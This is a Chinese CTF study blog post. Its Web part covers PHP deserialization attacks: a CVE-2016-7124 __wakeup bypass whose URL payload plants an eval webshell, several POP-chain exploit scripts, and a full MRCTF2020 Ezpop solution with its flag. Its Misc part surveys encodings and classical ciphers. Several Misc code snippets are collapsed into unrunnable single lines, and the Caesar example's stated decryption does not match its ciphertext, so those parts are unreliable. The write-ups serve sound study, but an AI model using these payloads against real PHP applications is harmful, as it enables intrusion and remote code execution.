---
title: "第六周周报"
published: 2026-12-20
description: "PHP 反序列化的进阶绕过（CVE-2016-7124、session 反序列化、POP 链）与 Misc 的常见编码、古典密码整理。"
image: 'cover.jpg'
tags: [CTF, PHP, 反序列化, POP链, Misc, 周报]
category: 周报
direction: ["Web", "Misc"]
draft: false
lang: ''
---


## web

接上周的php反序列化

### 如何绕过__wakeup()

我找了网上的一个

#### CVE-2016-7124

```php
<?php
error_reporting(0);
class sunset{
    public $name='makabaka';
    public $age='18';
    function __wakeup(){
$this->age = "18";
    }
    function __destruct(){
$path='flag.php';
$file_get=file_put_contents($path,$this->name);
    }
}
$flag = $_GET['flag'];
$unser = unserialize($flag);
```

##### 代码分析

- 类名: sunset
- 属性名: name 和age
- 魔术方法: wakeup和destruct

在代码中这里用到了反序列化函数`unserialize` , 只要用到这个函数是里面就会检测类sunset 里面有没有wakeup()方法 ，如果有的话就会执行这个方法 这里的 wakeup()没有太大的作用然后后面的 destruct打开了一个flag.php文件，然后把$this-->name 的值作为内容写入flag.php里面

```php
O:6:"sunset":2:{s:4:"makabaka"}
```

![img](img-01.png)

对上面代码进行序列化

- O 代表是一个对象
- 6 长度为6 "sunset"
- 2 表示里面有两个属性
- s: 4:name 表示属性的长度为4
- s:8:makabaka 属性的长度为8

在上面的代码中我们可以看到`destruct` 方法把name的东西写入`flag.php`里面这里我们可以直接写入shell

但是由于进行`destruct` 之前会进行`wakeup`方法 所以需要先绕过`wakeup` 这里需要增加类的属性值使大于类里面的就可以绕过>2

```http
http://127.0.0.1/1.php/?flag=O:6:%22sunset%22:5:{s:4:%22name%22;s:41:%22%3C?php%20phpinfo();@eval($_POST[%27shell%27]);?%3E%22;s:3:%22age%22;s:2:%2218%22;}
```

![img](img-02.png)

##### 示例

```php
<?php
class SoFun{
  protected $file='index.php';
  function __destruct(){
    if(!empty($this->file)) {
      if(strchr($this-> file,"\\")===false &&  strchr($this->file, '/')===false)
        show_source(dirname (__FILE__).'/'.$this ->file);// 读取文件里面的内容
      else
        die('Wrong filename.');
    }
  }
  function __wakeup(){
   $this-> file='index.php';
  }
  public function __toString()//必须返回一个字符串
   { return '' ;
  }
}
if (!isset($_GET['file'])){
  show_source('index.php');
}
else{
  $file=base64_decode($_GET['file']);
  echo unserialize($file);
}
 ?> #<!--key in flag.php-->
```

- 构造序列化的对象：O:5:"SoFun":**1**:
- `绕过__wakeup()`：O:5:"SoFun":**2**:

上面类的属性为 protected 可以加上 \00*\00绕过之后进行base64绕过

```php
http://127.0.0.1/index.php?file=Tzo1OiJTb0Z1biI6Mjp7Uzo3OiJcMDAqXDAwZmlsZSI7czo4OiJmbGFnLnBocCI7fQ==
```

[![img](img-03.png)](img-03.png)

### SEESION反序列化漏洞

PHP在session存储和读取时,都会有一个序列化和反序列化的过程，PHP内置了多种处理器用于存取 $_SESSION 数据，都会对数据进行序列化和反序列化
在php.ini中有以下配置项，wamp的默认配置如图

[![img](img-04.png)](img-04.png)

[![img](img-05.png)](img-05.png)

`session.save_path` **设置session的存储路径**
`session.save_handler` **设定用户自定义存储函数如果想使用PHP内置会话存储机制之外的可以使用本函数(数据库等方式)**
`session.auto_start` **指定会话模块是否在请求开始时启动一个会话**
`session.serialize_handler` **定义用来序列化/反序列化的处理器名字。默认使用php（<5.5.4）**

#### session 的存储机制

php中session中的内容是以文件方式来存储的,由由`session.save_handler`来决定。文件名由`sess_sessionid`命名，文件内容则为session序列化后的值。

**session.serialize_handler是用来设置session的序列化引擎的，除了默认的PHP引擎之外，还存在其他引擎，不同的引擎所对应的session的存储方式不相同。**

| 引擎                     | session存储方式                                              |
| :----------------------- | :----------------------------------------------------------- |
| php(php<5.5.4)           | 存储方式是，键名+竖线`                                       |
| php_serialize(php>5.5.4) | 存储方式是，经过serialize()函数序列化处理的键和值（将session中的key和value都会进行序列化） |
| php_binary               | 存储方式是，键名的长度对应的ASCII字符+键名+经过serialize()函数序列化处理的值 |

在PHP (php<5.5.4) 中默认使用的是PHP引擎，如果要修改为其他的引擎，只需要添加代码`ini_set('session.serialize_handler', '需要设置的引擎名');`进行设置

##### php_serialize 引擎

```php
<?php
    ini_set('session.serialize_handler','php_serialize');
    session_start();

    $_SESSION['name'] = 'sunset';
?>
```

[![img](img-06.png)](img-06.png)

这里汇总seesion存储路径存储一个序列化后的文件

内容为`a:1:{s:4:"name";s:6:"sunset";}`

其中`a:1` 是使用php_serialize引擎都会加上的，同时使用*php_serialize会把session里面的key和value都会反序列化*

- a代表的是一个数组

##### php引擎

```php
<?php
    session_start();

    $_SESSION['name'] = 'sunset';
?>
```

[![img](img-07.png)](img-07.png)

内容为`name|s:6:"sunset";`

这里name 为键值 `s:6:"sunset"` 是sunset序列化后的结果

php引擎存储方式为：`键值名 | 序列化后的值`

##### php_binary 引擎

```php
<?php
highlight_file(__FILE__);
ini_set('session.serialize_handler','php_binary');
session_start();

$_SESSION['name'] = 'sunset';
?>
```

[![img](img-08.png)](img-08.png)

返回值

```php
names:6:"sunset";
```

前面那个是一个特殊字符 因为`php_binary` 序列化的过程中，会把数据编码为二进制格式，需要把数据长度信息加入到编码数据的开头，这样在解码的时候才可以读取数据，也是为了在解码的时候确定数据的长度。`实质上是不可见字符，然后可以对照ascii表`

[![img](img-09.png)](img-09.png)

### POP链（网络大神的）

#### 思路

利用现有的环境，找到一系列的代码或者调用指令，然后构造成一组连续的调用链，然后进行攻击。任何一条链子的构造，我们都要先找到它的头和尾，pop链也不例外，pop链的头部一般是用户能传入参数的地方，而尾部是可以执行我们操作的地方，比如说读写文件，执行命令等等；找到头尾之后，从尾部(我们执行操作的地方)开始，看它在哪个方法中，怎么样可以调用它，一层一层往上倒推，直到推到头部为止，也就是我们传参的地方，一条pop链子就出来了；在ctf中，头部一般都会是GET或者POST传参，然后可能就有一个`unserialize`直接将我们传入的参数反序列化了，尾部都是拿flag的地方；然后一环连着一环构成pop链

#### 例题1

> 有php反序列化漏洞是因为有不安全的魔术方法，魔术方法会自己调用，我们构造恶意的exp就可以来触发他，有时候的漏洞代码不在魔术方法里面，在普通的方法中，我们应该寻找魔术方法是否调用了同名的函数，然后用同名函数名和类的属性和魔术方法联系起来

```php
<?php
class test {
    protected $ClassObj;
    function __construct() {
        $this->ClassObj = new normal();
    }
    function __destruct() {
        $this->ClassObj->action();
    }
}
class normal {
    function action() {
        echo "HelloWorld";
    }
}
class evil {
    private $data;
    function action() {
        eval($this->data);
    }
}

unserialize($_GET['a']);
?>
```

上面代码的危险函数是evil类里面的`eval` 我们需要把命令写入eval()里面，这里的action()函数有2个我们需要调用的是下面的`class evil` 这里代码的流程是先有一个`test` 类然后我们创建对象的时候调用`__construct` 方法之后会在创建一个新的`normal` 对象然后就调用了函数`action()` 输出`HelloWorld`

这里可以先创建一个test类然后利用test类创建一个`evil` 对象再通过对象写入危险函数

- EXP

```php
<?php
highlight_file(__FILE__);
class test {
    protected $ClassObj;
    function __construct() {
        $this->ClassObj = new evil();
    }
    function __destruct() {
        $this->ClassObj->action();
    }
}
class evil {
    private $data='phpinfo();';

}
$b= new test();
echo urlencode(serialize($b));
///http://127.0.0.1/1.php?a=O%3A4%3A%22test%22%3A1%3A%7Bs%3A11%3A%22%00%2A%00ClassObj%22%3BO%3A4%3A%22evil%22%3A1%3A%7Bs%3A10%3A%22%00evil%00data%22%3Bs%3A10%3A%22phpinfo%28%29%3B%22%3B%7D%7D 
```

[![img](img-10.png)](img-10.png)

[![img](img-11.png)](img-11.png)

#### 例题2

```php+HTML
<?php
highlight_file(__FILE__);
class Hello
{
    public $source;
    public $str;
    public function __construct($name)
    {
        $this->str=$name;
    }
    public function __destruct()
    {
        $this->source=$this->str;
        echo $this->source;
    }
}
class Show
{
    public $source;
    public $str;
    public function __toString()
    {
        $content = $this->str['str']->source;
        return $content;
    }
}

class Uwant
{
    public $params;
    public function __construct(){
        $this->params='phpinfo();';
    }
    public function __get($key){
        return $this->getshell($this->params);
    }
    public function getshell($value)
    {
        eval($this->params);
    }
}
$a = $_GET['a'];
unserialize($a);
?>
```

- 这段代码的含义：

通过GET传入a参数`-->` 对传入的内容进行反序列化`-->` 分别传入`Hello Show Uwant` 里面`-->` 创建`Hello`类的对象时候调用`__construct` 方法把传递的参数存在了`$str`里面在该对象被销毁的时候调用`__destruct` 方法，并且把`$str` 的值给到了`$source`里面并且通过echo输出，然后创建`Show` 对象会调用`__toString` 方法返回`$str`的值`str['str']->source` ,创建`Uwant` 方法的时候调用了`__construct` 然后把`phpinfo();` 存入了`$params` 里面然后访问这个属性时`然后get没有$key参数` 会调用`__get` 方法并且调用`getshell)()` 方法然后把`$params` 里面的内容写到`eval`然后输出

> 这里需要先把`Hello`类里面的`$this-->str`变成对象这样才可以继续让`Show `里面的类`__toString` 执行，然后把`Show`类的`$this->str['str']`赋值成对象，来调用`Uwant`类中的`__get()`

- EXP

```php
<?php
highlight_file(__FILE__);
class Hello
{
	public $source;
	public $str;
}
class Show
{
	public $source;
	public $str;
}
class Uwant
{
	public $params='phpinfo();';
}
$a = new Hello();
$b = new Show();
$c = new Uwant();
$a -> str = $b;
$b -> str['str'] = $c;
echo urlencode(serialize($a));
```

[![img](img-12.png)](img-12.png)

[![img](img-13.png)](img-13.png)

#### 例题3

[[MRCTF2020\]Ezpop](https://buuoj.cn/challenges#[MRCTF2020]Ezpop)

[![img](img-14.png)](img-14.png)

```php
<?php
//flag is in flag.php
//WTF IS THIS?
//Learn From https://ctf.ieki.xyz/library/php.html#%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E9%AD%94%E6%9C%AF%E6%96%B9%E6%B3%95
//And Crack It!
class Modifier {
    protected  $var;
    public function append($value){
        include($value);
    }
    public function __invoke(){
        $this->append($this->var);
    }
}

class Show{
    public $source;
    public $str;
    public function __construct($file='index.php'){
        $this->source = $file;
        echo 'Welcome to '.$this->source."<br>";
    }
    public function __toString(){
        return $this->str->source;
    }

    public function __wakeup(){
        if(preg_match("/gopher|http|file|ftp|https|dict|\.\./i", $this->source)) {
            echo "hacker";
            $this->source = "index.php";
        }
    }
}

class Test{
    public $p;
    public function __construct(){
        $this->p = array();
    }

    public function __get($key){
        $function = $this->p;
        return $function(); //这会直接调用到__invoke
    }
}

if(isset($_GET['pop'])){
    @unserialize($_GET['pop']);
}
else{
    $a=new Show;
    highlight_file(__FILE__);
}
```

> 这里通过get方法传入一个get参数，如果没有传入pop参数然后就调用`Show`方法 显示源码，这里的思路就是在`Modifier` 类里面有一个`include` 函数如果可以调用就可以通过文件包含，包含`flag.php` 文件然后使用php伪协议就可以获取flag

有关`Test`类的魔术方法简介就往[__invoke](https://www.cnblogs.com/superwinner/p/17260940.html#__invoke) 看

[![img](img-15.png)](img-15.png)

`Show`类

[![img](img-16.png)](img-16.png)

`__wakeup` 在反序列化的时候会直接被触发里面的正则匹配了一些敏感的关键词 然后`preg_match`函数对s ource进行访问会触发`__toString` 然后这个方法又会访问str里面的source 我们创建一个新的`Test`类，里面没有source，然后会触发`__get()` 方法，函数返回的时候我们再创建一个`Modifier`类 之后又会触发`__invoke` 方法然后用`Modifier` 的var读取flag.php

[![img](img-17.png)](img-17.png)

```
头 -> Show::__wakeup() -> Show::__toString() -> Test::__get() -> Modifier::__invoke() -> Modifier::append -> 尾
```

- exp

```php
<?php
class Modifier {
    protected  $var = 'php://filter/read=convert.base64-encode/resource=flag.php';
}

class Show{
    public $source;
    public $str;
    public function __construct()
    {
        $this->str=new Test();
    }
}
class Test{
    public $p;
    public function __get($key)
    {
        $function = $this->p;
        return $function();
    }

}
$hack=new Show();
$hack->source=new Show();
$hack->source->str->p=new Modifier();
echo urlencode(serialize($hack));
```

[![img](img-18.png)](img-18.png)

```
flag{197b01ca-3562-4896-aedf-812a5686bb24}
```

## Misc

### 编码与古典密码

#### 常见编码

##### Base64编码

Base64是CTF中出场率最高的编码方式。它的原理是将二进制[ 数据](https://security.zone.ci/secarticles/wx/561411.html#)每3个字节一组（24bit），分成4组6bit，每组映射到一个可打印字符（A-Za-z0-9+/），最后补足=号。判断一段文本是否是Base64很简单：看它是否只包含A-Za-z0-9+/=，且长度是4的倍数。更明显的特征是结尾的等号——当然也有无等号变种。

##### 十六进制与ASCII

Hex编码（十六进制）也是CTF中常见的编码方式。一串十六进制字符串如”666C6167″对应的就是”flag”的ASCII码。在CTF中，Hex编码常以\x开头（C风格）或0x开头出现，也可能直接在题目中用连续十六进制字符表示。ASCII码的十进制/八进制形式也会出现，建议牢记几个关键字符的编码值：A=65、a=97、0=48、{=123。

```
# Hex解码hex_str="666C61677B746573745F6865787D"bytes.fromhex(hex_str).decode()&nbsp;# flag{test_hex}# ASCII十进制"102 108 97 103"&nbsp;→ flag# \x十六进制格式\x66\x6c\x61\x67 → flag
```

##### URL编码

URL编码（Percent-Encoding）在Web方向的CTF题中极其常见。它的形式是%后跟两位十六进制，例如%66%6c%61%67代表flag。URL编码常用于绕过WAF检测或隐藏敏感字符。注意：有时候题目会进行双重URL编码（%25变成%），这时需要多层解码才能看到真实内容。



```
# URL编码原始:flag{test}&nbsp;编码:%66%6c%61%67%7b%74%65%73%74%7d# 双重编码 %25%36%36... 需解码两次# Python解码from urllib.parse import unquoteunquote("%66%6c%61%67")&nbsp;# flag
```

##### 其他常见编码

| 编码类型 | 特征 | CTF常见场景 | | — | — | — | | Base32 | 大写字母+数字2-7，无等号或=号 | 文件名、图片Exif信息 | | Base58 | 去掉0/O/I/l的Base64变种 | 比特币地址相关题 | | Base36 | 数字+小写字母 | 短链接/压缩表示 | | Quoted-Printable | =后跟两位Hex | 邮件编码题 | | Unicode编码 | \u0066\u006c形式 | JavaScript混淆 | | UUencode | 以M开头的行 | 老旧系统中的编码 |

#### 古典密码

##### 凯撒密码（Caesar Cipher）

凯撒密码是最简单的移位密码——将字母表中的每个字母向后（或向前）移动固定位数。CTF中最经典的特征是：一段看起来像英文的乱码，字母都在A-Z范围内，但拼不出有意义的单词。这时候尝试暴力枚举所有25种移位，看哪一组能组成英文单词或Flag格式。RoT13（移位13位）作为凯撒的特例，在CTF中出场率极高，因为它是字母表的一半，编码解码用同一个操作。

```
# 凯撒密码cipher =&nbsp;"judwgu{F3S0_K3D0_Q0P_L3D_U3ID9}"# 移位3解密得flag{C3R0_C3S0_R0S_I3S_F3RG9}def caesar_decrypt(text,shift):&nbsp; &nbsp; res=""&nbsp; &nbsp;&nbsp;for&nbsp;c in text:&nbsp; &nbsp; &nbsp; &nbsp;&nbsp;if&nbsp;c.isalpha():&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; base=ord("A")if&nbsp;c.isupper()else&nbsp;ord("a")&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; res+=chr((ord(c)-base-shift)%26+base)&nbsp; &nbsp; &nbsp; &nbsp;&nbsp;else:res+=c&nbsp; &nbsp;&nbsp;return&nbsp;res
```

##### 维吉尼亚密码（Vigenère Cipher）

维吉尼亚密码是凯撒密码的升级版——它使用一个关键词作为密钥，每个字母的移位量由关键词对应位置的字母决定。在CTF中，维吉尼亚密码的特征是：明文和密文都是英文字母，但相同的字母在密文中被加密成不同的字符。常见解题方法包括Kasiski测试（找重复子串求密钥长度）和Index of Coincidence（重合指数法）。不过大部分CTF题目会直接给出密钥或密钥提示。



```
# 维吉尼亚密码# KEY+HELLO → RIJVS# 工具：dcode.fr/vigenere-cipher / CyberChef-Vigenère Decodedef&nbsp;vigenere_decrypt(cipher,key):&nbsp; &nbsp; res=""&nbsp; &nbsp; k=0&nbsp; &nbsp;&nbsp;for&nbsp;c&nbsp;in&nbsp;cipher:&nbsp; &nbsp; &nbsp; &nbsp;&nbsp;if&nbsp;c.isalpha():&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; base=ord("A")if&nbsp;c.isupper()else&nbsp;ord("a")&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; s=ord(key[k%len(key)].upper())-ord("A")&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; res+=chr((ord(c)-base-s)%26+base)&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; k+=1&nbsp; &nbsp; &nbsp; &nbsp;&nbsp;else:res+=c&nbsp; &nbsp;&nbsp;return&nbsp;res
```

##### Atbash密码

Atbash密码是字母表的镜像替换——A↔Z、B↔Y、C↔X……它的特点是字母位置对称，即加密和解密是同一个操作。在CTF中，Atbash密码常与其他编码组合使用。识别特征非常明显：如果一段文本看起来字母完全反过来了（例如zool代表“lloo”对应的词），那很可能就是Atbash密码。



```
# Atbash密码# ATBASH → ZGYZHSdef&nbsp;atbash(text):&nbsp; &nbsp; res=""&nbsp; &nbsp;&nbsp;for&nbsp;c&nbsp;in&nbsp;text:&nbsp; &nbsp; &nbsp; &nbsp;&nbsp;if&nbsp;c.isalpha():&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; base=ord("A")if&nbsp;c.isupper()else&nbsp;ord("a")&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; res+=chr(base+25-(ord(c)-base))&nbsp; &nbsp; &nbsp; &nbsp;&nbsp;else:res+=c&nbsp; &nbsp;&nbsp;return&nbsp;res# CyberChef搜索Atbash一键解码
```

##### 培根密码（Bacon Cipher）

培根密码用5位二进制（A/B）来表示一个字母，如AAAAA代表A、AAAAB代表B。CTF中培根密码的识别特征是：一段只包含两种字符（或两种字体/大小写）的文本，长度是5的倍数。常见的变种是用字体差异、大小写差异、甚至空白字符差异来隐藏编码。例如一段看起来正常的话，但部分字母是大写——大写算B、小写算A，连起来就是培根密码。

```
#&nbsp;培根密码#&nbsp;A=0 B=1，AABBB=00011→D#&nbsp;大小写隐写：小写A/大写B，拼接二进制串#&nbsp;工具：www.dcode.fr/bacon-cipher
```

#### 摩斯密码与信号编码

```
# 摩斯密码.... . .-.. .-..&nbsp;--- &nbsp;.-- --- .-. .-.. -.. → HELLO WORLD# 字母.-=A&nbsp;-...=B&nbsp;-.-.=C&nbsp;-..=D .=E..-.=F&nbsp;--.=G ....=H ..=I .---=J-.-=K .-..=L&nbsp;--=M -.=N ---=O.--.=P --.-=Q .-.=R ...=S -=T..-=U ...-=V .--=W -..-=X-.--=Y --..=Z# 数字0----- 1.---- 2..--- 3...-- 4....-5.....&nbsp;6-....&nbsp;7--... 8---.. 9----.# CTF变种：点划替换为0/1、·/—等符号
```



除了摩斯密码，CTF中还可能出现旗语（Semaphore Flag）、二进制时钟编码（Binary Clock）、波利比乌斯方阵（Polybius Square）等信号编码题型。

##### 旗语（Semaphore Flag）

用两面手持小旗（常见红黄对角配色）的手臂方位来传信的国际视觉编码。把圆周按 45° 分成 8 个方位，左右手各举一面旗，两个方位的组合对应 A–Z 中的字母。

![旗语图解](img-19.png)

看图里两条手臂指向哪两个方位（常被简化成类似钟表指针的线条），对照标准字母表得到字母。先确认图是正面还是背面视角，背面图左右会镜像。

```
A  = 左手下垂 + 右手斜下
K  = 左手向上 + 右手斜下
数字 = 先打「数字」信号，再用 A–K 表示 1–9、0（J 用于切回字母）
```

##### 二进制时钟编码（Binary Clock）

用灯亮/灭表示时间的时钟。最常见的是 **BCD 二进制时钟**：时、分、秒各拆成十位和个位，共 6 列；每列 4 位，通常从下到上权值为 1、2、4、8，亮为 1、灭为 0。

**另一种**是“真二进制”时钟：时、分、秒分别写成完整二进制数，例如 10:25:30 → 1010 / 11001 / 11110；也有把整段时间编码成一个大整数的变体。看每列数值是否只到 9、是否有 4 位分组，可区分 BCD 与纯二进制。

##### 波利比乌斯方阵（Polybius Square）

把字母排进 5×5 方格，每个字母用「行、列」两个坐标表示，所以一个字母对应两位数字。标准英文字母方阵把 I/J 合并在一格，25 格正好放下 26 个字母。

```
    1 2 3 4 5
1   A B C D E
2   F G H I K    （I/J 同格）
3   L M N O P
4   Q R S T U
5   V W X Y Z
```

**例子**：HELLO → H=23、E=15、L=31、L=31、O=34，得到 `23 15 31 31 34`；反过来按坐标对查格子即可还原。H 在第 2 行第 3 列，所以是 23。